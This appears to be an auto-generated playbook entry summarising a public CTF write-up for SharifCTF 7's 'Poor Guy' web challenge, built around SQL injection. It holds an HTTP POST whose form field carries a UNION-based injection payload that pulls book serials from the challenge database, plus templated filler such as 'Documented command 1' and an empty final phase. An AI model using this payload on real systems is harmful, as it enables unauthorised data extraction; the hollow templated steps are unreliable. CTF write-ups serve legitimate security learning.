# Poor Guy (web, 150p)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F765CD913747C97C`
> Repository: p4-team/ctf
> Original path: 2016-12-16-sharifctf7/web_150_poor_guy/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-12-16-sharifctf7/web_150_poor_guy/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** 2016 12 16 Sharifctf 7
**Difficulty:** 

## Description

Public 2016 12 16 sharifctf 7 write-up for Poor Guy (web, 150p).

## Concept

Public 2016 12 16 sharifctf 7 write-up for Poor Guy (web, 150p).

## Objective

Reproduce the documented solution for Poor Guy (web, 150p) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
database : book_shop
table : books 
some of the columns :
	book_id
	book_name
	book_serial
	book_isbn
	book_cover
	is_premium

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** POST /index.php HTTP/1.1
Host: ctf.sharif.edu:8086
[...]

book_selection=\' or true UNION SELECT 1,2,3,4,5,6,book_serial,8 FROM book_shop.books LIMIT 1 OFFSET 5; #

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** [...]

[...]

## Source

- Repository: `p4-team/ctf`
- Path: `2016-12-16-sharifctf7/web_150_poor_guy/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-12-16-sharifctf7/web_150_poor_guy/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
